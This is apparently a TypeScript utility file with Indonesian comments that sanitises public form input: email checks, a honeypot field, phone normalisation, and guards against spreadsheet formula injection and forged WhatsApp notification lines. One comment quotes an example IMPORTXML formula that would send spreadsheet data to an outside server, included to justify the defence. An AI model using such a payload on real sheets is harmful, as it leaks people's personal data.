/**
 * Pembersihan nilai yang datang dari formulir publik (lead & pendaftaran
 * bootcamp), sebelum dipakai di dua tujuan yang sama-sama membaca teks sebagai
 * perintah, bukan sebagai data.
 *
 * Dikumpulkan di satu berkas tanpa impor Next supaya bisa diuji langsung, dan
 * supaya route berikutnya yang menulis ke Sheet tidak perlu mengingat ulang
 * aturan yang sama.
 */

/**
 * Panjang wajar untuk satu isian form. Bukan aturan bisnis, cuma pagar: tanpa
 * ini satu kiriman berisi ratusan ribu karakter mendarat utuh di spreadsheet
 * dan di pesan WhatsApp panitia, dan tidak ada isian sah yang sepanjang itu.
 */
export const DEFAULT_MAX_LENGTH = 120;

/** Alamat email sah bisa panjang; 254 adalah batas dari RFC 5321. */
export const EMAIL_MAX_LENGTH = 254;

/**
 * Bentuk alamat email yang diterima setiap formulir di app ini.
 *
 * Dikumpulkan di sini karena sebelumnya ditulis ulang di EMPAT tempat dengan
 * dua pola yang berbeda: checkout, tombol beli, formulir konsultasi STS, dan
 * penukaran hadiah bootcamp. Bedanya halus dan justru itu masalahnya, karena
 * dua di antaranya adalah sisi klien dan sisi server dari satu formulir yang
 * sama: pola yang lebih longgar di server berarti tombol belinya menolak
 * alamat yang sebenarnya diterima, atau sebaliknya.
 *
 * Yang dipakai adalah pola paling ketat dari keempatnya, yang meminta ekor
 * domain minimal dua huruf. Tidak ada TLD satu huruf, jadi tidak ada alamat
 * sah yang hilang karenanya.
 *
 * Sengaja tidak mencoba menegakkan RFC 5322: validasi email yang benar-benar
 * lengkap tidak mungkin lewat regex, dan yang menentukan alamatnya sungguhan
 * atau bukan tetap email yang dikirim ke sana.
 */
export const EMAIL_PATTERN = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

/** Apakah `value` berbentuk alamat email. Dipangkas dulu di pemanggil. */
export function isEmail(value: string): boolean {
  return EMAIL_PATTERN.test(value);
}

/**
 * Nilai form yang sudah dipangkas dan dibatasi panjangnya, atau string kosong
 * kalau yang datang bukan teks.
 */
export function readField(value: unknown, maxLength: number = DEFAULT_MAX_LENGTH): string {
  if (typeof value !== 'string') return '';
  return value.trim().slice(0, maxLength);
}

/**
 * Nama isian jebakan di formulir publik.
 *
 * Isiannya disembunyikan dari manusia (di luar layar, tanpa tab, tanpa
 * autocomplete), jadi yang mengisinya hampir pasti bot yang mengisi setiap
 * input yang ditemuinya. Namanya sengaja terdengar wajar supaya bot tidak
 * melewatinya.
 */
export const ISIAN_JEBAKAN = 'situs';

/**
 * Apakah kiriman ini mengisi isian jebakan. Pemanggil membalas sukses tanpa
 * menulis apa pun, supaya bot tidak belajar bahwa kirimannya ditolak.
 */
export function kenaJebakan(body: Record<string, unknown>): boolean {
  const nilai = body[ISIAN_JEBAKAN];
  return typeof nilai === 'string' && nilai.trim() !== '';
}

/** Karakter pembuka yang membuat Sheets memperlakukan isi sel sebagai rumus. */
const FORMULA_STARTERS = new Set(['=', '+', '-', '@']);

/**
 * Nilai yang aman ditulis ke Google Sheets lewat webhook Apps Script.
 *
 * `appendRow()` dan `setValues()` mengurai sel persis seperti orang yang
 * mengetiknya: sel yang diawali "=", "+", "-", atau "@" jadi rumus. Artinya
 * pengisi form publik bisa menanam `=IMPORTXML("https://.../?d="&JOIN(",",A1:Z200))`
 * di kolom nama, dan seluruh daftar peserta terkirim ke server dia begitu
 * panitia membuka sheet-nya.
 *
 * Tanda kutip tunggal di depan adalah penanda "paksa jadi teks" milik Sheets
 * sendiri, jadi selnya tetap terbaca sama oleh manusia tapi tidak pernah
 * dieksekusi. Membuang karakternya ditolak sebagai alternatif: nomor WhatsApp
 * yang sah memang diawali "+", dan menghapusnya diam-diam merusak data yang
 * benar demi menahan yang jahat.
 *
 * Jalur Sheets API di bootcampSheet.ts tidak butuh ini: seluruh penulisannya
 * memakai `valueInputOption: 'RAW'`, yang memang tidak mengurai rumus.
 */
export function sheetSafe(value: string): string {
  if (!value) return value;
  return FORMULA_STARTERS.has(value[0]) ? `'${value}` : value;
}

/** Sama seperti sheetSafe, untuk seluruh nilai teks dalam satu payload. */
export function sheetSafePayload<T extends Record<string, unknown>>(payload: T): T {
  const out: Record<string, unknown> = {};
  for (const [key, value] of Object.entries(payload)) {
    out[key] = typeof value === 'string' ? sheetSafe(value) : value;
  }
  return out as T;
}

/**
 * Nilai yang aman ditempel ke notifikasi WhatsApp panitia.
 *
 * Notifikasinya berbentuk blok berbaris tetap ("Nama: ...", "WhatsApp: ...")
 * yang dibaca tim sebagai kabar resmi dari sistem. Satu baris baru di dalam
 * isian sudah cukup untuk memalsukan blok kedua, lengkap dengan nomor
 * WhatsApp pengirimnya sendiri, supaya tim menghubungi nomor itu.
 *
 * Yang dinetralkan hanya baris barunya, bukan tanda bintang penebal WhatsApp:
 * nama usaha yang memakai "*" itu ada, dan teks tebal dalam satu baris tidak
 * bisa menyusun blok palsu yang meyakinkan.
 */
export function oneLine(value: string): string {
  return value.replace(/\s+/g, ' ').trim();
}

/**
 * Digit nomor telepon dari isian yang diketik atau ditempel, untuk formulir
 * yang kode negaranya dipilih terpisah (CTAForm).
 *
 * Kasus yang ditangani di sini adalah nomor yang DITEMPEL dari kontak
 * WhatsApp, yang selalu berbentuk "+62 812-...". Isian itu hanya menyimpan
 * digit, jadi tanda "+" hilang begitu nilainya disimpan, dan kode negaranya
 * tertinggal di depan nomor lalu digandakan saat dikirim ("+6262812..."). Di
 * titik ini "+" masih terbaca, jadi kode negara yang sama dengan pilihan di
 * formulir bisa dibuang dengan yakin.
 */
export function digitTeleponDariInput(raw: string, dial: string): string {
  const isian = raw.trim();
  let digits = isian.replace(/\D/g, '');
  if (isian.startsWith('+') || isian.startsWith('00')) {
    if (isian.startsWith('00')) digits = digits.slice(2);
    if (digits.startsWith(dial)) digits = digits.slice(dial.length);
  }
  return digits;
}

/** Nomor nasional terpendek yang diterima. Di bawah ini hampir pasti salah ketik. */
const NOMOR_NASIONAL_MIN = 6;

/** Batas E.164: kode negara dan nomor nasional tidak lebih dari 15 digit. */
const E164_MAKS = 15;

/**
 * Nomor lengkap berawalan "+kode negara", atau null kalau isiannya tidak
 * mungkin nomor telepon.
 *
 * Kode negara yang diketik TANPA "+" hanya dibuang untuk Indonesia, dan hanya
 * pada bentuk "628..." sepanjang 11 digit atau lebih. Untuk negara lain aturan
 * yang sama tidak aman: nomor nasional India boleh diawali "91", jadi membuang
 * awalan itu merusak nomor yang benar. Di Indonesia, nomor telepon rumah yang
 * kode areanya diawali 62 (mis. 0627) paling panjang 10 digit setelah nol
 * dibuang, sehingga batas 11 digit hanya bisa dicapai nomor seluler yang
 * diketik dengan kode negaranya.
 */
export function nomorTeleponLengkap(digits: string, dial: string): string | null {
  let nasional = digits.replace(/\D/g, '').replace(/^0+/, '');
  if (dial === '62' && nasional.startsWith('628') && nasional.length >= 11) {
    nasional = nasional.slice(2);
  }
  if (nasional.length < NOMOR_NASIONAL_MIN || dial.length + nasional.length > E164_MAKS) {
    return null;
  }
  return `+${dial}${nasional}`;
}
